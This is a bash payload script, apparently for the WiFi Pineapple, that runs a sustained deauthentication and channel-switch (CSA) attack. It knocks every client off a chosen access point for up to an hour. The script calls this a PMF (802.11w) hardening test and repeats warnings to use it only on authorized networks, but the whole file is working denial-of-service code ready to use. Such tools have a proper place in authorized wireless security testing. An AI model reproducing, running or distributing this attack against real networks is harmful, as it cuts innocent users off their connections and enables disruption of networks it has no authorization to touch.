#!/bin/bash
# Title: The Squanch
# Author: DaGromflomite
# Description: Sustained reauth/deauth availability test against the Recon-selected AP. Locks the AP channel and loops deauth-all / channel-switch (CSA) / combined on every client until the chosen window ends or you press a button, then restores Recon. Built on the firmware's PINEAPPLE_DEAUTH primitives (the method from hidden_network_reauth), so it actually fires on this build. For resilience / PMF (802.11w) testing of networks you own or are authorized to test.
# Version: 1.0
#
# Generalizes /root/payloads/recon/access_point/hidden_network_reauth (DaGromflomite)
# and the Hak5 channel-capture pattern: target from the Recon selection, channel
# locked with PINEAPPLE_EXAMINE_BSSID, released with PINEAPPLE_EXAMINE_RESET.
# Authorized engagements only.

# ---- target from the Recon selection ----
bssid="${_RECON_SELECTED_AP_BSSID:-${_RECON_SELECTED_AP_MAC_ADDRESS:-}}"
channel="${_RECON_SELECTED_AP_CHANNEL:-}"
ssid="${_RECON_SELECTED_AP_SSID:-${_RECON_SELECTED_AP_BEACONED_SSID:-AP}}"
enc="${_RECON_SELECTED_AP_ENCRYPTION_TYPE:-unknown}"
clients="${_RECON_SELECTED_AP_CLIENT_COUNT:-0}"
ssid="${ssid//$'\n'/ }"; ssid="${ssid//$'\r'/ }"; ssid="${ssid//$'\t'/ }"

channel_locked=0
LOCK_WINDOW=30

cleanup() {
    if (( channel_locked )); then
        PINEAPPLE_EXAMINE_RESET && channel_locked=0 || LOG "Failed to resume channel hopping"
    fi
}
trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

fail() { LOG "$1"; ERROR_DIALOG "$1"; exit 1; }

# ---- must be launched on an AP from Recon ----
if [[ ! "$bssid" =~ ^([[:xdigit:]]{2}:){5}[[:xdigit:]]{2}$ ]] || [[ ! "$channel" =~ ^[0-9]+$ ]]; then
    fail "Select an access point in Recon first (BSSID and channel required)."
fi

# ---- PMF / WPA3: deauth gets rejected - that's the PASS condition for a hardening test ----
if printf '%s' "$enc" | grep -qi "wpa3\|sae"; then
    conf=$(CONFIRMATION_DIALOG "AP looks like WPA3/PMF ($enc).
If PMF (802.11w) is on, deauth is IGNORED - that is the
PASS result for a hardened network. Run it anyway?") || exit 0
    [[ "$conf" == "${DUCKYSCRIPT_USER_CONFIRMED:-1}" ]] || exit 0
fi

# ---- reauth type ----
csa="Channel-Switch (CSA)"
all="Deauth all clients"
both="Combined (deauth + CSA)"
mode=$(LIST_PICKER "Squanch $ssid ($clients clients)" "$both" "$all" "$csa" "$both") || exit 0

# ---- duration ----
d1="1 min"; d5="5 min"; d15="15 min"; d60="60 min (cap)"
dsel=$(LIST_PICKER "Run for how long?" "$d5" "$d1" "$d5" "$d15" "$d60") || exit 0
case "$dsel" in
    "$d1")  D=60   ;;
    "$d5")  D=300  ;;
    "$d15") D=900  ;;
    "$d60") D=3600 ;;
    *)      D=300  ;;
esac

conf=$(CONFIRMATION_DIALOG "THE SQUANCH
$ssid ($bssid) ch $channel
mode: $mode
for ${dsel}.

Knocks EVERY client off this AP for
the whole window. Authorized nets only.
Press a button any time to stop.
Go?") || exit 0
[[ "$conf" == "${DUCKYSCRIPT_USER_CONFIRMED:-1}" ]] || exit 0

send_reauth() {
    case "$mode" in
        "$csa")  PINEAPPLE_DEAUTH_CLIENT_CSA "$bssid" "$channel" ;;
        "$all")  PINEAPPLE_DEAUTH_CLIENT_ALL "$bssid" "FF:FF:FF:FF:FF:FF" "$channel" ;;
        "$both") PINEAPPLE_DEAUTH_CLIENT_ALL "$bssid" "FF:FF:FF:FF:FF:FF" "$channel"
                 PINEAPPLE_DEAUTH_CLIENT_CSA "$bssid" "$channel" ;;
    esac
}

relock() { PINEAPPLE_EXAMINE_BSSID "$bssid" "$((LOCK_WINDOW + 5))"; }

channel_locked=1
relock || fail "Could not lock the AP channel."
LOG "Squanching $ssid on ch $channel for ${dsel} (mode: $mode). Button to stop."

start=$(date +%s); last_lock=$start; bursts=0
while :; do
    now=$(date +%s); elapsed=$((now - start))
    [ "$elapsed" -ge "$D" ] && break
    if [ $((now - last_lock)) -ge "$LOCK_WINDOW" ]; then relock; last_lock=$now; fi
    send_reauth
    bursts=$((bursts + 1))
    [ $((bursts % 10)) -eq 1 ] && LOG "  squanching... ${elapsed}s/${D}s  (press a button to stop)"
    if command -v WAIT_FOR_BUTTON_PRESS >/dev/null 2>&1; then
        WAIT_FOR_BUTTON_PRESS 2 && { LOG "stopped by button"; break; }
    else
        sleep 2
    fi
done

cleanup

ALERT "Squanch done: $ssid ($bssid)
mode $mode, ~$(( $(date +%s) - start ))s, $bursts bursts.

Result = what you observed:
- clients dropped + stayed off  -> VULNERABLE (no PMF)
- clients unaffected            -> PROTECTED (PMF/802.11w)
Recon hopping restored."
exit 0
